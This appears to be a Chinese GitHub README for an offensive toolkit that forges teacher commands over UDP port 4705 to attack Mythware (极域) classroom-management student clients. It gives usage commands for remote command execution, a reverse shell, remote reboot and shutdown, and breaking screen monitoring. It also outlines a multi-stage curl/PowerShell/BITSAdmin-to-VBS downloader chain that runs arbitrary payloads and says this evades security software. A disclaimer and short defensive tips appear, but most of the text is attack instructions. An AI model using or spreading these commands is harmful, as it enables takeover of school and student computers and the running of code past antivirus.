# JiyuUdpAttack

> 极域电子教室 UDP 重放攻击研究与渗透测试工具集

[![Python](https://img.shields.io/badge/Python-3.6+-blue?logo=python)](https://www.python.org/)
[![Platform](https://img.shields.io/badge/Platform-Windows-blue?logo=windows)](https://www.microsoft.com/windows)
[![License](https://img.shields.io/badge/License-MIT-green)](LICENSE)

---

## 📖 项目简介

**JiyuUdpAttack** 是一个针对**极域电子教室**网络通信协议的安全性研究和渗透测试工具集。该项目通过对极域电子教室的 UDP 通信协议进行分析，实现了远程命令执行、屏幕控制绕过、反弹 Shell 等安全测试功能，旨在帮助安全研究人员和教育机构发现并修复潜在的安全漏洞。

> **⚠️ 免责声明**：本项目仅供安全研究和授权测试使用。未经授权使用本工具攻击他人系统属于违法行为，使用者需自行承担法律责任。请在获得目标系统所有者明确授权后进行测试。

---

## ✨ 功能特性

| 功能模块             | 描述                                                     |
| -------------------- | -------------------------------------------------------- |
| 🖥️ **远程命令执行**  | 在目标机器上执行任意系统命令（如 `cmd.exe /c ipconfig`） |
| 📨 **消息推送**      | 向目标学生端发送自定义弹窗消息                           |
| 🔄 **远程重启/关机** | 批量远程重启或关闭目标计算机                             |
| 🛡️ **屏幕控制绕过**  | 脱离/恢复极域电子教室的屏幕监控（需管理员权限）          |
| 💻 **反弹 Shell**    | 在目标机器上建立反向 Shell 连接（需目标出网）            |
| 🔍 **信息获取**      | 获取目标机器的 IP 地址及学生端监听端口                   |
| 📦 **任意程序部署**  | 通过 VBS 下载器在目标机器远程执行任意程序                |
| ⏱️ **循环攻击**      | 支持设置循环次数和时间间隔，实现持续测试                 |

---

## 🛠️ 技术栈

| 类别         | 技术                                          |
| ------------ | --------------------------------------------- |
| **核心工具** | JiyuUdpAttackTool.exe（基于 UDP 协议重放）    |
| **下载器**   | VBScript（MSXML2.XMLHTTP + ADODB.Stream）     |
| **批量下载** | Batch Script（curl / PowerShell / BITSAdmin） |
| **通信协议** | UDP（默认端口 4705）                          |
| **平台支持** | Windows 7/10/11                               |

---

## 🚀 快速开始

### 前置条件

- Windows 操作系统（目标机需安装极域电子教室学生端）
- 攻击机与目标机网络互通
- 目标机防火墙允许 UDP 端口通信（默认 4705）
- 管理员权限（部分功能需要）

### 工具使用

#### 1. 下载器部署（远程程序执行）

攻击流程分为三步：

```mermaid
graph LR
    A[UDP攻击工具] -->|远程执行| B[VBS 下载命令]
    B -->|下载| C[Downloader.vbs]
    C -->|下载并执行| D[任意目标程序]
```

**步骤说明：**

1. **通过 UDP 攻击工具在目标机器上执行远程命令**，运行 `RunDownloader.bat` 脚本中的任一下载命令，下载并执行 `Downloader.vbs`：
   - 方法1：`curl` 下载
   - 方法2：`PowerShell` 下载
   - 方法3：`BITSAdmin` 后台下载
2. **`Downloader.vbs`** 根据其中定义的 `DOWNLOAD_URL` 下载最终目标程序并执行

---

#### 2. JiyuUdpAttackTool 命令行使用

```bash
JiyuUdpAttackTool.exe [-h] -ip IP [-p P] [-msg MSG] [-c C] [-l L] [-t T] [-e {r,s,g,nc,break,continue}]
```

##### 参数说明

| 参数   | 类型   | 必填 | 默认值 | 描述                                          |
| ------ | ------ | ---- | ------ | --------------------------------------------- |
| `-ip`  | string | ✅   | -      | 目标机器的 IP 地址                            |
| `-p`   | int    | ❌   | 4705   | 目标学生端监听的 UDP 端口                     |
| `-msg` | string | ❌   | -      | 发送自定义消息（如 `-msg "Hello!"`）          |
| `-c`   | string | ❌   | -      | 执行系统命令（如 `-c "cmd.exe /c ipconfig"`） |
| `-l`   | int    | ❌   | 1      | 命令/消息循环执行次数                         |
| `-t`   | int    | ❌   | 22     | 循环执行的时间间隔（秒）                      |
| `-e`   | enum   | ❌   | -      | 额外功能选项（见下表）                        |

##### 额外功能选项（`-e`）

| 选项       | 功能             | 说明                                 |
| ---------- | ---------------- | ------------------------------------ |
| `r`        | 重启（Reboot）   | 远程重启目标计算机                   |
| `s`        | 关机（Shutdown） | 远程关闭目标计算机                   |
| `g`        | 获取信息         | 获取目标 IP 及学生端监听端口         |
| `nc`       | 反弹 Shell       | 需目标机器出网，退出使用 `exit` 命令 |
| `break`    | 脱离屏幕控制     | 需要管理员权限                       |
| `continue` | 恢复屏幕控制     | 恢复极域屏幕监控                     |

##### 使用示例

```bash
# 1. 向目标发送消息
JiyuUdpAttackTool.exe -ip 192.168.1.100 -msg "Hello World!"

# 2. 远程执行命令
JiyuUdpAttackTool.exe -ip 192.168.1.100 -c "cmd.exe /c ipconfig"

# 3. 循环执行命令（3次，间隔10秒）
JiyuUdpAttackTool.exe -ip 192.168.1.100 -c "calc.exe" -l 3 -t 10

# 4. 远程重启目标
JiyuUdpAttackTool.exe -ip 192.168.1.100 -e r

# 5. 获取目标信息
JiyuUdpAttackTool.exe -ip 192.168.1.100 -e g

# 6. 脱离屏幕控制（需管理员权限）
JiyuUdpAttackTool.exe -ip 192.168.1.100 -e break

# 7. 反弹 Shell
JiyuUdpAttackTool.exe -ip 192.168.1.100 -e nc

# 8. 组合使用：发送消息后重启
JiyuUdpAttackTool.exe -ip 192.168.1.100 -msg "系统将在10秒后重启" -e r
```

---

## 📁 项目结构

```
JiyuUdpAttack/
├── LICENSE                      # 📄 MIT 许可证
├── README.md                    # 📖 项目文档
├── JiyuUdpAttackTool.exe        # 🔧 UDP 攻击核心工具
├── Downloader.vbs               # 📜 VBS 下载器脚本
├── RunDownloader.bat            # 🖥️ 批处理下载触发器
```

### 文件说明

| 文件                    | 描述                                                                                                |
| ----------------------- | --------------------------------------------------------------------------------------------------- |
| `JiyuUdpAttackTool.exe` | 核心 UDP 重放攻击工具，源自 [ht0Ruial/Jiyu_udp_attack](https://github.com/ht0Ruial/Jiyu_udp_attack) |
| `Downloader.vbs`        | VBScript 下载器，通过 HTTP 下载并执行远程程序                                                       |
| `RunDownloader.bat`     | Batch 脚本，包含 curl/PowerShell/BITSAdmin 三种下载方式                                             |

---

## ⚙️ 攻击原理

### UDP 重放攻击

极域电子教室的学生端默认监听 UDP 端口 4705，接收教师端发来的控制指令。本工具通过构造合法的 UDP 数据包，模拟教师端向学生端发送指令，从而实现：

1. **指令注入**：将恶意指令伪装成教师端合法数据包
2. **命令执行**：利用极域自身的命令执行机制运行系统命令
3. **状态控制**：发送屏幕锁定/解锁、重启/关机等控制指令

### 下载器执行链

```
UDP攻击 → 远程执行 RunDownloader.bat 脚本中的任一下载命令
         ↓
    从远程服务器下载 Downloader.vbs
         ↓
    Downloader.vbs 下载并执行最终 payload
```

这种多级下载方式可以有效绕过部分安全软件的检测。

---

## 🔧 环境配置建议

### 攻击机环境

```bash
# 确保防火墙允许出站 UDP 通信
netsh advfirewall firewall add rule name="UDP Out" dir=out protocol=udp action=allow

# 测试与目标机的网络连通性
ping 192.168.1.100
```

### 目标机要求

- 极域电子教室学生端正常运行（默认端口 4705）
- 允许 UDP 入站通信（通常极域已配置防火墙规则）
- 部分功能（如 `-e break`）需要管理员权限

---

## 🛡️ 防御建议

如果你是极域电子教室的管理员，建议采取以下措施加强安全防护：

1. **修改默认端口**：更改学生端监听端口（非 4705）
2. **网络隔离**：将教学网络与普通网络进行 VLAN 隔离
3. **部署 EDR**：在教师机和学生机上部署端点检测与响应工具
4. **监控异常流量**：对 UDP 4705 端口的异常流量进行监控告警

---

## 📚 参考资料

- [极域电子教室官网](https://www.mythware.com/)
- [ht0Ruial/Jiyu_udp_attack](https://github.com/ht0Ruial/Jiyu_udp_attack) - 原始 UDP 攻击工具

---

## 🤝 贡献指南

欢迎提交 Issue 和 Pull Request！

### 代码规范

- 工具使用清晰命名，添加必要的使用说明
- 安全测试工具需包含明确的免责声明
- 文档更新需同步到 README

### 提交 Pull Request

1. 清晰描述 PR 解决的问题或新增功能
2. 确保功能在 Windows 环境下测试通过
3. 更新相关文档说明

---

## 📄 许可证

本项目采用 MIT 许可证。详见 [LICENSE](LICENSE) 文件。

---

## 🙏 致谢

- [ht0Ruial](https://github.com/ht0Ruial) - 提供 UDP 攻击核心工具

---

## 📮 联系方式

如有问题或建议，欢迎通过以下方式联系：

- 提交 [GitHub Issue](https://github.com/yangsongh/JiyuUdpAttack/issues)
- 邮件联系：18675864731@163.com

---

> **⚠️ 重要提醒**：本工具仅用于安全研究和授权测试。任何未经授权的使用均属违法行为，使用者需自行承担全部法律责任。请遵守当地法律法规，在获得明确授权后方可使用。
